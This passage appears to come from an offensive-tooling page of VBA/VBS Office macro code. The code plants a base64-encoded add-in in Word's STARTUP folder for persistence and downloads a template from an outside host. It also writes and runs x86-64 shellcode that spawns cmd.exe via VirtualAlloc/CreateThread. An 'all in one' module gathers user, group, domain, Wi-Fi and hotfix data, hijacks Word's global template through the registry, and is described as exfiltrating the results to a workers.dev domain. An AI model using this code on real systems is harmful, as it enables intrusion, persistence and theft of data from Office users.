    sBase64 = sBase64 & "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAnFJNT8MwDL0j8R+q3rd0HCY0"
    sBase64 = sBase64 & "eUFoCHHgY9IKnKPEbSPSJEqyif17nBVKEZzIye/Zfnl2AlfvvSkOGKJ2dl0u5lVZ"
    sBase64 = sBase64 & "oJVOaduuy+f6dnZZFjEJq4RxFtflEWN5xc/PYBucx5A0xoIkbFyXXUp+xViUHfYi"
    sBase64 = sBase64 & "ziltKdO40ItEMLTMNY2WeOPkvkeb2EVVLRm+J7QK1cyPguWguDqk/4oqJ7O/+FIf"
    sBase64 = sBase64 & "PelxqLH3RiTkj7nTzJVLPbCRhdolYWrdI6+IHgFsRYuRL4ANAby6oGKuGQLYdCII"
    sBase64 = sBase64 & "mWh/mZwguPbeaCkS7ZU/aBlcdE0qnk5mi9wNbFoCNMAO5T7odMxSUwj32uLpgiEg"
    sBase64 = sBase64 & "V0G0QfjuRE4Q7KQwuKHReSNMRGDfBGxc74UlOTZGpPcWn33tbvIWPlt+kpMRX3Xq"
    sBase64 = sBase64 & "dl7IwcufPOyIRUXuRwMjAXf0GMFkdeq1Laqvmt+JvL6X4VfyxXJe0Tnt64ujqcfv"
    sBase64 = sBase64 & "wj8AAAD//wMAUEsBAi0AFAAGAAgAAAAhANFP1Q60AQAAfggAABMAAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAAFtDb250ZW50X1R5cGVzXS54bWxQSwECLQAUAAYACAAAACEAHpEat+8A"
    sBase64 = sBase64 & "AABOAgAACwAAAAAAAAAAAAAAAADtAwAAX3JlbHMvLnJlbHNQSwECLQAUAAYACAAA"
    sBase64 = sBase64 & "ACEAnfifE88CAAB8CwAAEQAAAAAAAAAAAAAAAAANBwAAd29yZC9kb2N1bWVudC54"
    sBase64 = sBase64 & "bWxQSwECLQAUAAYACAAAACEA4v+6LCwBAAA/BAAAHAAAAAAAAAAAAAAAAAALCgAA"
    sBase64 = sBase64 & "d29yZC9fcmVscy9kb2N1bWVudC54bWwucmVsc1BLAQItABQABgAIAAAAIQB2BWgB"
    sBase64 = sBase64 & "TU8AAAC8AAATAAAAAAAAAAAAAAAAAHkMAAB3b3JkL3ZiYVByb2plY3QuYmluUEsB"
    sBase64 = sBase64 & "Ai0AFAAGAAgAAAAhANBVdpIsBwAADSIAABUAAAAAAAAAAAAAAAAA91sAAHdvcmQv"
    sBase64 = sBase64 & "dGhlbWUvdGhlbWUxLnhtbFBLAQItABQABgAIAAAAIQAIFGDvvwAAABUBAAAeAAAA"
    sBase64 = sBase64 & "AAAAAAAAAAAAAFZjAAB3b3JkL19yZWxzL3ZiYVByb2plY3QuYmluLnJlbHNQSwEC"
    sBase64 = sBase64 & "LQAUAAYACAAAACEAbddtzqsCAADyCgAAEAAAAAAAAAAAAAAAAABRZAAAd29yZC92"
    sBase64 = sBase64 & "YmFEYXRhLnhtbFBLAQItABQABgAIAAAAIQDxvKpHvQMAAKALAAARAAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAACpnAAB3b3JkL3NldHRpbmdzLnhtbFBLAQItABQABgAIAAAAIQDIyBbXGgYA"
    sBase64 = sBase64 & "AIkzAAAaAAAAAAAAAAAAAAAAABZrAAB3b3JkL2dsb3NzYXJ5L2RvY3VtZW50Lnht"
    sBase64 = sBase64 & "bFBLAQItABQABgAIAAAAIQCHCh+mxAMAALALAAAaAAAAAAAAAAAAAAAAAGhxAAB3"
    sBase64 = sBase64 & "b3JkL2dsb3NzYXJ5L3NldHRpbmdzLnhtbFBLAQItABQABgAIAAAAIQCD0LXl5gAA"
    sBase64 = sBase64 & "AK0CAAAlAAAAAAAAAAAAAAAAAGR1AAB3b3JkL2dsb3NzYXJ5L19yZWxzL2RvY3Vt"
    sBase64 = sBase64 & "ZW50LnhtbC5yZWxzUEsBAi0AFAAGAAgAAAAhAP8xYYLGCwAA/nMAAA8AAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAjXYAAHdvcmQvc3R5bGVzLnhtbFBLAQItABQABgAIAAAAIQCEfzLSlQEA"
    sBase64 = sBase64 & "AGwEAAAUAAAAAAAAAAAAAAAAAICCAAB3b3JkL3dlYlNldHRpbmdzLnhtbFBLAQIt"
    sBase64 = sBase64 & "ABQABgAIAAAAIQD8cBrGDgIAACcHAAASAAAAAAAAAAAAAAAAAEeEAAB3b3JkL2Zv"
    sBase64 = sBase64 & "bnRUYWJsZS54bWxQSwECLQAUAAYACAAAACEAfSFU1BwMAAD9dAAAGAAAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAACFhgAAd29yZC9nbG9zc2FyeS9zdHlsZXMueG1sUEsBAi0AFAAGAAgAAAAh"
    sBase64 = sBase64 & "ACbe+khvAQAALQQAAB0AAAAAAAAAAAAAAAAA15IAAHdvcmQvZ2xvc3Nhcnkvd2Vi"
    sBase64 = sBase64 & "U2V0dGluZ3MueG1sUEsBAi0AFAAGAAgAAAAhAF0ItvthAgAA3ggAABsAAAAAAAAA"
    sBase64 = sBase64 & "AAAAAAAAgZQAAHdvcmQvZ2xvc3NhcnkvZm9udFRhYmxlLnhtbFBLAQItABQABgAI"
    sBase64 = sBase64 & "AAAAIQCH9amxdgEAAPMCAAARAAAAAAAAAAAAAAAAABuXAABkb2NQcm9wcy9jb3Jl"
    sBase64 = sBase64 & "LnhtbFBLAQItABQABgAIAAAAIQAhGK9ZawEAAMUCAAAQAAAAAAAAAAAAAAAAAMiZ"
    sBase64 = sBase64 & "AABkb2NQcm9wcy9hcHAueG1sUEsFBgAAAAAUABQASQUAAGmcAAAAAA=="
    WriteBase64ToFile sBase64, Environ$("APPDATA") & "\Microsoft\Word\STARTUP\normal.wll"
End Sub
```

### Stealthier way to spawn cmd.exe - shellcode from vbs
```vbs
' ============================================================
'  Download a file
' ============================================================
Function DownloadFile(sURL, sPath)
    Dim oHTTP
    Set oHTTP = CreateObject("MSXML2.XMLHTTP")
    oHTTP.Open "GET", sURL, False
    oHTTP.Send

    If oHTTP.Status = 200 Then
        Dim oStream
        Set oStream = CreateObject("ADODB.Stream")
        oStream.Type = 1 ' adTypeBinary
        oStream.Open
        oStream.Write oHTTP.responseBody
        oStream.SaveToFile sPath, 2 ' adSaveCreateOverWrite
        oStream.Close
        Set oStream = Nothing
        DownloadFile = True
    Else
        DownloadFile = False
    End If

    Set oHTTP = Nothing
End Function

' ============================================================
'  Downloading the template
' ============================================================
Private Function DownloadTemplate() As String
Dim sURL
    sURL = "https://stelteru.github.io/Normal.dotm"

    Set fso = CreateObject("Scripting.FileSystemObject")
    If Not fso.FolderExists(Environ$("APPDATA") & "\Microsoft\Word\STARTUP") Then
        fso.CreateFolder Environ$("APPDATA") & "\Microsoft\Word\STARTUP"
    End If

    If DownloadFile(sURL, Environ$("APPDATA") & "\Microsoft\Word\STARTUP\normal.wll") Then
        DownloadTemplate = "Template downloaded" & vbCrLf
    Else
        DownloadTemplate = "Template failed to download" & vbCrLf
    End If
    Exit Function

ErrHandler:
    DownloadTemplate = "  (error: " & Err.Description & ")" & vbCrLf
End Function
```

### Alternative: Persistence via Word Addins (write via b64 decode)
Save the sc file
```vbs
Function WriteBase64ToFile(sBase64, sPath)
    Dim oXML, oNode, oStream

    Set oXML = CreateObject("MSXML2.DOMDocument")
    Set oNode = oXML.CreateElement("b64")
    oNode.DataType = "bin.base64"
    oNode.Text = sBase64

    Set oStream = CreateObject("ADODB.Stream")
    oStream.Type = 1 ' adTypeBinary
    oStream.Open
    oStream.Write oNode.nodeTypedValue
    oStream.SaveToFile sPath, 2 ' adSaveCreateOverWrite
    oStream.Close

    Set oStream = Nothing
    Set oNode = Nothing
    Set oXML = Nothing
End Function

Public Sub Main()
    Dim sBase64
    sBase64 = ""
    sBase64 = sBase64 & "VUiNDYACAABXVlNIg+wo6JwAAABIjQ16AgAASInD6I0AAABIicZIhdt1B0iF9nUR"
    sBase64 = sBase64 & "6xxIidnoBgEAAEiFwHVI6+pIifHo9wAAAEiFwHU5ZUiLBCVgAAAASItAGEiLeCBI"
    sBase64 = sBase64 & "jWgg6wxIi08gSDnLdQpIiz9IOf117+slSDnOdPHovgAAAEiFwHTnSIPEKLoBAAAA"
    sBase64 = sBase64 & "SI0NDQIAAFteX13/4EiDxCi4ABAAAFteX13DkA8fQABXVlNlSIsEJWAAAABIi0AY"
    sBase64 = sBase64 & "SI1wIEiLQCBIOfB0YEiLWFBIhdt0UkSLQEhFMclmQdHoRQ+3wEKKFAlFOcFzMITS"
    sBase64 = sBase64 & "dDZmRoscS0GNe79FjVMgQID/GkUPQ9NEjVq/QYD7GXcDg8IgRDjSdQ9J/8Hrx4TS"
    sBase64 = sBase64 & "dQZIi0Ag6wdIiwDrmzHAW15fw5CQkJCQkJCQkJCQkJBBVUFUVVdWU0iJy0iNDS4B"
    sBase64 = sBase64 & "AABIg+xIZoE7TVp1D0hjQzxIAdiBOFBFAAB0BzHA6fwAAACLkIgAAABEi4iMAAAA"
    sBase64 = sBase64 & "hdJ06InQSAHYRItQIItwJIt4HESLaBgxwEkB2kQ56HPLRYscgkUxwEkB20eKJANC"
    sBase64 = sBase64 & "iiwBRYTkdA1J/8BBOOx06+miAAAAQITtD4WZAAAASAHASAHYD7cEMEiNBIOLPDg5"
    sBase64 = sBase64 & "10iNBDsPgoQAAABBAdFEOc9zfDH2ihQwhNJ0GID6LnQcSIP+Gg+EYf///4hUNCBI"
    sBase64 = sBase64 & "/8br4YD6Lg+FT////4nwSI1MJCDGRAQgLo1GAcZEBCBkjUYCxkQEIGyNRgPGRAQg"
    sBase64 = sBase64 & "bI1GBMZEBCAA6GL+//9IhcAPhBX///9IjUw3AUgB2UiJw+nv/v//SP/A6S3///9I"
    sBase64 = sBase64 & "g8RIW15fXUFcQV3DkJCQkFdpbkV4ZWMAa2VybmVsMzIuZGxsAGtlcm5lbGJhc2Uu"
    sBase64 = sBase64 & "ZGxsAGNtZC5leGUAAAAAAA=="
    
    WriteBase64ToFile sBase64, "C:\Users\Public\sc.bin"
End Sub
```
Run the sc file
```vbs
Option Explicit

' ---------------------------------------------------------------------------
' sc.bin loader (x86-64 shellcode)
'
' Import this module (File > Import File), then run RunScBin from the
' Immediate window or bind it to a shape.
'
' Requirements:
'   - 64-bit Office (the blob is x86-64)
'   - macros enabled for the document
'   - sc.bin on disk, path passed at the prompt
'
' The blob allocates its own buffers, resolves kernel32 from the PEB and
' blocks forever in ReadDirectoryChangesW. It keeps running while this Office
' process is alive; closing Word/Excel ends the thread and drops its handles.
'
' For authorized security testing only.
' ---------------------------------------------------------------------------

Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" ( _
    ByVal lpAddress As LongPtr, _
    ByVal dwSize As LongPtr, _
    ByVal flAllocationType As Long, _
    ByVal flProtect As Long) As LongPtr

Private Declare PtrSafe Function CreateThread Lib "kernel32" ( _
    ByVal lpThreadAttributes As LongPtr, _
    ByVal dwStackSize As LongPtr, _
    ByVal lpStartAddress As LongPtr, _
    ByVal lpParameter As LongPtr, _
    ByVal dwCreationFlags As Long, _
    ByVal lpThreadId As LongPtr) As LongPtr

Private Declare PtrSafe Sub CopyMemory Lib "kernel32" Alias "RtlMoveMemory" ( _
    ByVal Destination As LongPtr, _
    ByRef Source As Any, _
    ByVal Length As LongPtr)

Private Const MEM_COMMIT            As Long = &H1000
Private Const MEM_RESERVE           As Long = &H2000
Private Const PAGE_EXECUTE_READWRITE As Long = &H40

Public Sub RunScBin()
    Dim path As String

    path = InputBox("Path to sc.bin:", "sc.bin", "C:\Users\Public\sc.bin")
    If Len(path) = 0 Then Exit Sub
    RunBlob path
End Sub

Public Sub RunBlob(ByVal path As String)

#If Win64 Then
    ' 64-bit Office: matches the blob.
#Else
    MsgBox "sc.bin is x86-64 shellcode; use 64-bit Office."
    Exit Sub
#End If

    Dim f As Integer
    Dim n As Long
    Dim buf() As Byte
    Dim mem As LongPtr

    f = FreeFile
    Open path For Binary Access Read As #f
    n = LOF(f)
    If n = 0 Then
        Close #f
        MsgBox "Empty file: " & path
        Exit Sub
    End If
    ReDim buf(0 To n - 1)
    Get #f, , buf
    Close #f

    mem = VirtualAlloc(0, n, MEM_COMMIT Or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
    If mem = 0 Then
        MsgBox "VirtualAlloc failed: " & Err.LastDllError
        Exit Sub
    End If

    CopyMemory mem, buf(0), n

    If CreateThread(0, 0, mem, 0, 0, 0) = 0 Then
        MsgBox "CreateThread failed: " & Err.LastDllError
        Exit Sub
    End If

    Debug.Print "sc.bin started at 0x" & Hex(mem) & " (" & n & " bytes)"
End Sub
```

### All in one
Performs all the enumeration functions, saves the results in a string and exfiltrates it to a CloudFlare worker domain - pastes.stelter.workers.dev
```vbs
Option Explicit

' ============================================================
'  Windows API Declarations
' ============================================================

' --- User ---
Private Declare PtrSafe Function GetUserNameW Lib "advapi32.dll" ( _
    ByVal lpBuffer As LongPtr, _
    ByRef nSize As Long) As Long

' --- Domain ---
Private Declare PtrSafe Function NetGetJoinInformation Lib "netapi32.dll" ( _
    ByVal lpServer As LongPtr, _
    ByRef lpNameBuffer As LongPtr, _
    ByRef BufferType As Long) As Long

Private Declare PtrSafe Function NetApiBufferFree Lib "netapi32.dll" ( _
    ByVal Buffer As LongPtr) As Long

' --- Token / SID ---
Private Declare PtrSafe Function GetCurrentProcess Lib "kernel32.dll" () As LongPtr

Private Declare PtrSafe Function OpenProcessToken Lib "advapi32.dll" ( _
    ByVal ProcessHandle As LongPtr, _
    ByVal DesiredAccess As Long, _
    ByRef TokenHandle As LongPtr) As Long

Private Declare PtrSafe Function GetTokenInformation Lib "advapi32.dll" ( _
    ByVal TokenHandle As LongPtr, _
    ByVal TokenInformationClass As Long, _
    ByVal TokenInformation As LongPtr, _
    ByVal TokenInformationLength As Long, _
    ByRef ReturnLength As Long) As Long

Private Declare PtrSafe Function LookupAccountSidW Lib "advapi32.dll" ( _
    ByVal lpSystemName As LongPtr, _
    ByVal Sid As LongPtr, _
    ByVal Name As LongPtr, _
    ByRef cchName As Long, _
    ByVal ReferencedDomainName As LongPtr, _
    ByRef cchReferencedDomainName As Long, _
    ByRef peUse As Long) As Long

Private Declare PtrSafe Function CloseHandle Lib "kernel32.dll" ( _
    ByVal hObject As LongPtr) As Long

' --- Native Wifi API ---
Private Declare PtrSafe Function WlanOpenHandle Lib "wlanapi.dll" ( _
    ByVal dwClientVersion As Long, _
    ByVal pReserved As LongPtr, _
    ByRef pdwNegotiatedVersion As Long, _
    ByRef phClientHandle As LongPtr) As Long

Private Declare PtrSafe Function WlanCloseHandle Lib "wlanapi.dll" ( _
    ByVal hClientHandle As LongPtr, _
    ByVal pReserved As LongPtr) As Long

Private Declare PtrSafe Function WlanEnumInterfaces Lib "wlanapi.dll" ( _
    ByVal hClientHandle As LongPtr, _
    ByVal pReserved As LongPtr, _
    ByRef ppInterfaceList As LongPtr) As Long

Private Declare PtrSafe Function WlanGetProfileList Lib "wlanapi.dll" ( _
    ByVal hClientHandle As LongPtr, _
    ByRef pInterfaceGuid As Any, _
    ByVal pReserved As LongPtr, _
    ByRef ppProfileList As LongPtr) As Long

Private Declare PtrSafe Sub WlanFreeMemory Lib "wlanapi.dll" ( _
    ByVal pMemory As LongPtr)

' --- Service Control Manager ---
Private Declare PtrSafe Function OpenSCManagerW Lib "advapi32.dll" ( _
    ByVal lpMachineName As LongPtr, _
    ByVal lpDatabaseName As LongPtr, _
    ByVal dwDesiredAccess As Long) As LongPtr

Private Declare PtrSafe Function OpenServiceW Lib "advapi32.dll" ( _
    ByVal hSCManager As LongPtr, _
    ByVal lpServiceName As LongPtr, _
    ByVal dwDesiredAccess As Long) As LongPtr

Private Declare PtrSafe Function StartServiceW Lib "advapi32.dll" ( _
    ByVal hService As LongPtr, _
    ByVal dwNumServiceArgs As Long, _
    ByVal lpServiceArgVectors As LongPtr) As Long

Private Declare PtrSafe Function QueryServiceStatus Lib "advapi32.dll" ( _
    ByVal hService As LongPtr, _
    ByRef lpServiceStatus As SERVICE_STATUS) As Long

Private Declare PtrSafe Function CloseServiceHandle Lib "advapi32.dll" ( _
    ByVal hSCObject As LongPtr) As Long

' --- COM ---
Private Declare PtrSafe Function CoCreateInstance Lib "ole32.dll" ( _
    ByRef rclsid As Any, _
    ByVal pUnkOuter As LongPtr, _
    ByVal dwClsContext As Long, _
    ByRef riid As Any, _
    ByRef ppv As LongPtr) As Long

' --- Memory / Timing ---
Private Declare PtrSafe Sub CopyMemory Lib "kernel32.dll" Alias "RtlMoveMemory" ( _
    ByRef Destination As Any, _
    ByRef Source As Any, _
    ByVal Length As LongPtr)

Private Declare PtrSafe Function lstrlenW Lib "kernel32.dll" ( _
    ByVal lpString As LongPtr) As Long

Private Declare PtrSafe Sub Sleep Lib "kernel32.dll" ( _
    ByVal dwMilliseconds As Long)

' ============================================================
'  Types
' ============================================================

Private Type SERVICE_STATUS
    dwServiceType As Long
    dwCurrentState As Long
    dwControlsAccepted As Long
    dwWin32ExitCode As Long
    dwServiceSpecificExitCode As Long
    dwCheckPoint As Long
    dwWaitHint As Long
End Type

' ============================================================
'  Constants
' ============================================================

Private Const WLAN_API_VERSION          As Long = 2
Private Const ERROR_SUCCESS             As Long = 0
Private Const ERROR_SERVICE_NOT_ACTIVE  As Long = 1062

Private Const SIZEOF_INTERFACE_INFO     As Long = 532
Private Const SIZEOF_PROFILE_INFO       As Long = 516

Private Const NetSetupWorkgroupName     As Long = 2
Private Const NetSetupDomainName        As Long = 3

Private Const TOKEN_QUERY               As Long = &H8
Private Const TOKEN_GROUPS_CLASS        As Long = 2

Private Const CLSCTX_INPROC_SERVER      As Long = &H1

Private Const SC_MANAGER_CONNECT        As Long = &H1
Private Const SERVICE_QUERY_STATUS      As Long = &H4
Private Const SERVICE_START             As Long = &H10
Private Const SERVICE_RUNNING           As Long = &H4

' ============================================================
'  Helpers
' ============================================================

Private Function PtrToStr(ByVal ptr As LongPtr) As String
    Dim cch As Long
    If ptr = 0 Then Exit Function
    cch = lstrlenW(ptr)
    If cch = 0 Then Exit Function
    PtrToStr = Space$(cch)
    CopyMemory ByVal StrPtr(PtrToStr), ByVal ptr, CLngPtr(cch * 2)
End Function

Private Function ReadLong(ByVal base As LongPtr, ByVal offset As Long) As Long
    CopyMemory ReadLong, ByVal (base + offset), CLngPtr(4)
End Function

Private Function GetObjectFromPtr(ByVal ptr As LongPtr) As Object
    Dim obj As Object
    #If Win64 Then
        CopyMemory obj, ptr, CLngPtr(8)
    #Else
        CopyMemory obj, ptr, CLngPtr(4)
    #End If
    Set GetObjectFromPtr = obj
End Function

' ============================================================
'  WLAN AutoConfig Service Helper
' ============================================================

Private Function EnsureWlanSvc() As Boolean
    Dim hSCM As LongPtr, hSvc As LongPtr
    Dim ss As SERVICE_STATUS

    hSCM = OpenSCManagerW(0, 0, SC_MANAGER_CONNECT)
    If hSCM = 0 Then Exit Function

    ' Try with start + query access first
    hSvc = OpenServiceW(hSCM, StrPtr("WlanSvc"), SERVICE_QUERY_STATUS Or SERVICE_START)

    If hSvc = 0 Then
        ' Standard user may lack SERVICE_START; fall back to query-only
        hSvc = OpenServiceW(hSCM, StrPtr("WlanSvc"), SERVICE_QUERY_STATUS)
        If hSvc = 0 Then
            CloseServiceHandle hSCM
            Exit Function
        End If
        If QueryServiceStatus(hSvc, ss) <> 0 Then
            EnsureWlanSvc = (ss.dwCurrentState = SERVICE_RUNNING)
        End If
        CloseServiceHandle hSvc
        CloseServiceHandle hSCM
        Exit Function
    End If

    ' Check whether it is already running
    If QueryServiceStatus(hSvc, ss) <> 0 Then
        If ss.dwCurrentState = SERVICE_RUNNING Then
            EnsureWlanSvc = True
            GoTo Done
        End If
    End If

    ' Attempt to start the service
    If StartServiceW(hSvc, 0, 0) <> 0 Then
        Dim tries As Long
        For tries = 1 To 10
            Sleep 500
            If QueryServiceStatus(hSvc, ss) <> 0 Then
                If ss.dwCurrentState = SERVICE_RUNNING Then
                    EnsureWlanSvc = True
                    Exit For
                End If
            End If
        Next tries
    End If

Done:
    CloseServiceHandle hSvc
    CloseServiceHandle hSCM
End Function

' ============================================================
'  Logged-in User  (advapi32!GetUserNameW)
' ============================================================

Private Function GetLoggedInUser() As String
    Dim buf As String, cch As Long
    cch = 256
    buf = Space$(cch)
    If GetUserNameW(StrPtr(buf), cch) <> 0 Then
        GetLoggedInUser = Left$(buf, cch - 1)
    Else
        GetLoggedInUser = "(unavailable)"
    End If
End Function

' ============================================================
'  User Group Membership  (Token query)
' ============================================================

Private Function GetUserGroups() As String
    Dim hToken As LongPtr, bufSize As Long
    Dim buf() As Byte, pBuf As LongPtr
    Dim groupCount As Long, sidPtr As LongPtr
    Dim nameStr As String, domStr As String
    Dim cchName As Long, cchDom As Long, sidUse As Long
    Dim i As Long, out As String
    Dim grpOffset As Long, entrySize As Long, ptrSize As Long

    If OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, hToken) = 0 Then
        GetUserGroups = "    (token error)" & vbCrLf
        Exit Function
    End If

    GetTokenInformation hToken, TOKEN_GROUPS_CLASS, 0, 0, bufSize
    If bufSize = 0 Then
        CloseHandle hToken
        GetUserGroups = "    (no group data)" & vbCrLf
        Exit Function
    End If

    ReDim buf(0 To bufSize - 1)
    If GetTokenInformation(hToken, TOKEN_GROUPS_CLASS, VarPtr(buf(0)), bufSize, bufSize) = 0 Then
        CloseHandle hToken
        GetUserGroups = "    (query error)" & vbCrLf
        Exit Function
    End If
    CloseHandle hToken

    CopyMemory groupCount, buf(0), CLngPtr(4)
    If groupCount = 0 Then
        GetUserGroups = "    (none)" & vbCrLf
        Exit Function
    End If

    #If Win64 Then
        grpOffset = 8:  entrySize = 16: ptrSize = 8
    #Else
        grpOffset = 4:  entrySize = 8:  ptrSize = 4
    #End If

    pBuf = VarPtr(buf(0))

    For i = 0 To groupCount - 1
        sidPtr = 0
        CopyMemory sidPtr, ByVal (pBuf + CLngPtr(grpOffset + i * entrySize)), CLngPtr(ptrSize)

        If sidPtr <> 0 Then
            cchName = 256: cchDom = 256
            nameStr = Space$(cchName)
            domStr = Space$(cchDom)

            If LookupAccountSidW(0, sidPtr, StrPtr(nameStr), cchName, _
                                 StrPtr(domStr), cchDom, sidUse) <> 0 Then
                nameStr = Left$(nameStr, cchName)
                domStr = Left$(domStr, cchDom)
                If Len(domStr) > 0 Then
                    out = out & "    " & domStr & "\" & nameStr & vbCrLf
                Else
                    out = out & "    " & nameStr & vbCrLf
                End If
            End If
        End If
    Next i

    If Len(out) = 0 Then out = "    (none)" & vbCrLf
    GetUserGroups = out
End Function

' ============================================================
'  Domain / Workgroup  (netapi32!NetGetJoinInformation)
' ============================================================

Private Function GetLoggedInDomain() As String
    Dim pName As LongPtr, joinStatus As Long
    If NetGetJoinInformation(0, pName, joinStatus) = ERROR_SUCCESS Then
        GetLoggedInDomain = PtrToStr(pName)
        Select Case joinStatus
            Case NetSetupDomainName:    GetLoggedInDomain = GetLoggedInDomain & "  (Domain)"
            Case NetSetupWorkgroupName: GetLoggedInDomain = GetLoggedInDomain & "  (Workgroup)"
        End Select
        NetApiBufferFree pName
    Else
        GetLoggedInDomain = "(unavailable)"
    End If
End Function

' ============================================================
'  Saved Wi-Fi Networks  (wlanapi)
' ============================================================

Private Function GetWifiNetworks() As String
    Dim hClient As LongPtr, negVer As Long, rc As Long
    Dim pIfList As LongPtr, ifCount As Long
    Dim pProfList As LongPtr, profCount As Long
    Dim guid(0 To 15) As Byte
    Dim profName As String
    Dim i As Long, j As Long
    Dim out As String

    rc = WlanOpenHandle(WLAN_API_VERSION, 0, negVer, hClient)

    If rc = ERROR_SERVICE_NOT_ACTIVE Then
        If EnsureWlanSvc() Then
            rc = WlanOpenHandle(WLAN_API_VERSION, 0, negVer, hClient)
        Else
            GetWifiNetworks = "  (WLAN AutoConfig service is not running)" & vbCrLf
            Exit Function
        End If
    End If

    If rc <> ERROR_SUCCESS Then
        GetWifiNetworks = "  (WLAN error " & rc & ")" & vbCrLf
        Exit Function
    End If

    rc = WlanEnumInterfaces(hClient, 0, pIfList)
    If rc <> ERROR_SUCCESS Then
        WlanCloseHandle hClient, 0
        GetWifiNetworks = "  (interface enum error " & rc & ")" & vbCrLf
        Exit Function
    End If

    ifCount = ReadLong(pIfList, 0)
    If ifCount = 0 Then
        out = "  (no wireless adapters found)" & vbCrLf
        GoTo Cleanup
    End If

    For i = 0 To ifCount - 1
        CopyMemory guid(0), ByVal (pIfList + 8 + CLngPtr(i) * SIZEOF_INTERFACE_INFO), CLngPtr(16)

        rc = WlanGetProfileList(hClient, guid(0), 0, pProfList)
        If rc <> ERROR_SUCCESS Then GoTo NextIf

        profCount = ReadLong(pProfList, 0)

        For j = 0 To profCount - 1
            profName = Space$(256)
            CopyMemory ByVal StrPtr(profName), _
                       ByVal (pProfList + 8 + CLngPtr(j) * SIZEOF_PROFILE_INFO), _
                       CLngPtr(512)
            Dim nul As Long
            nul = InStr(profName, vbNullChar)
            If nul > 0 Then profName = Left$(profName, nul - 1)

            out = out & "  " & profName & vbCrLf
        Next j

        WlanFreeMemory pProfList
NextIf:
    Next i

Cleanup:
    WlanFreeMemory pIfList
    WlanCloseHandle hClient, 0
    If Len(out) = 0 Then out = "  (no saved networks)" & vbCrLf
    GetWifiNetworks = out
End Function

' ============================================================
'  List Folder Contents
' ============================================================

Private Function ListFolder(ByVal folderPath As String) As String
    Dim fso As Object, fld As Object, sf As Object, f As Object
    Dim out As String

    On Error GoTo ErrHandler
    Set fso = CreateObject("Scripting.FileSystemObject")

    If Not fso.FolderExists(folderPath) Then
        ListFolder = "  (folder not found)" & vbCrLf
        Exit Function
    End If

    Set fld = fso.GetFolder(folderPath)

    For Each sf In fld.SubFolders
        out = out & "  " & sf.Name & "/" & vbCrLf
    Next sf

    For Each f In fld.Files
        out = out & "  " & f.Name & vbCrLf
    Next f

    If Len(out) = 0 Then out = "  (empty)" & vbCrLf
    ListFolder = out
    Exit Function

ErrHandler:
    ListFolder = "  (access denied)" & vbCrLf
End Function

' ============================================================
'  Installed Hotfixes  (WMI via CoCreateInstance)
' ============================================================

Private Function GetHotfixes() As String
    Dim hr As Long, pLocator As LongPtr
    Dim locator As Object, services As Object
    Dim results As Object, item As Object
    Dim out As String

    ' CLSID_SWbemLocator {76A64158-CB41-11D1-8B02-00600806D9B6}
    Dim clsid(0 To 15) As Byte
    clsid(0) = &H58: clsid(1) = &H41: clsid(2) = &HA6: clsid(3) = &H76
    clsid(4) = &H41: clsid(5) = &HCB: clsid(6) = &HD1: clsid(7) = &H11
    clsid(8) = &H8B: clsid(9) = &H2:  clsid(10) = &H0: clsid(11) = &H60
    clsid(12) = &H8: clsid(13) = &H6: clsid(14) = &HD9: clsid(15) = &HB6

    ' IID_IDispatch {00020400-0000-0000-C000-000000000046}
    Dim iid(0 To 15) As Byte
    iid(0) = &H0:  iid(1) = &H4:  iid(2) = &H2:  iid(3) = &H0
    iid(4) = &H0:  iid(5) = &H0:  iid(6) = &H0:  iid(7) = &H0
    iid(8) = &HC0: iid(9) = &H0:  iid(10) = &H0: iid(11) = &H0
    iid(12) = &H0: iid(13) = &H0: iid(14) = &H0: iid(15) = &H46

    hr = CoCreateInstance(clsid(0), 0, CLSCTX_INPROC_SERVER, iid(0), pLocator)
    If hr < 0 Then
        GetHotfixes = "  (COM error &H" & Hex$(hr) & ")" & vbCrLf
        Exit Function
    End If

    On Error GoTo ErrHandler
    Set locator = GetObjectFromPtr(pLocator)
    Set services = locator.ConnectServer(".", "root\cimv2")
    Set results = services.ExecQuery( _
        "SELECT HotFixID, Description, InstalledOn FROM Win32_QuickFixEngineering")

    For Each item In results
        out = out & "  " & item.HotFixID
        If Len(item.Description & "") > 0 Then out = out & "  " & item.Description
        If Len(item.InstalledOn & "") > 0 Then out = out & "  (" & item.InstalledOn & ")"
        out = out & vbCrLf
    Next item

    If Len(out) = 0 Then out = "  (none)" & vbCrLf
    GetHotfixes = out
    Exit Function

ErrHandler:
    GetHotfixes = "  (WMI error: " & Err.Description & ")" & vbCrLf
End Function

' ============================================================
'  Registry Key Creation
' ============================================================

Private Function CreateRegKey() As String
    Dim ws As Object
    Dim keyPath As String

    On Error GoTo ErrHandler
    Set ws = CreateObject("WScript.Shell")
    keyPath = "HKCU\Software\Microsoft\Office\16.0\Word\Options\GlobalDotName"
    ws.RegWrite keyPath, "C:\Users\Public\Office\Normal", "REG_SZ"
    CreateRegKey = "  Created: " & keyPath & " = ""C:\Users\Public\Office\Normal""" & vbCrLf
    Exit Function

ErrHandler:
    CreateRegKey = "  (error: " & Err.Description & ")" & vbCrLf
End Function

' ============================================================
'  Download a file
' ============================================================
Function DownloadFile(sURL, sPath)
    Dim oHTTP
    Set oHTTP = CreateObject("MSXML2.XMLHTTP")
    oHTTP.Open "GET", sURL, False
    oHTTP.Send

    If oHTTP.Status = 200 Then
        Dim oStream
        Set oStream = CreateObject("ADODB.Stream")
        oStream.Type = 1 ' adTypeBinary
        oStream.Open
        oStream.Write oHTTP.responseBody
        oStream.SaveToFile sPath, 2 ' adSaveCreateOverWrite
        oStream.Close
        Set oStream = Nothing
        DownloadFile = True
    Else
        DownloadFile = False
    End If

    Set oHTTP = Nothing
End Function

' ============================================================
'  Downloading the template
' ============================================================
Private Function DownloadTemplate() As String
    Dim sURL
    sURL = "https://stelteru.github.io/Normal.dotm"

    Set fso = CreateObject("Scripting.FileSystemObject")
    If Not fso.FolderExists("C:\Users\Public\Office") Then
        fso.CreateFolder "C:\Users\Public\Office"
    End If

    If DownloadFile(sURL, "C:\Users\Public\Office\Normal.dotm") Then
        DownloadTemplate = "Template downloaded" & vbCrLf
    Else
        DownloadTemplate = "Template failed to download" & vbCrLf
    End If
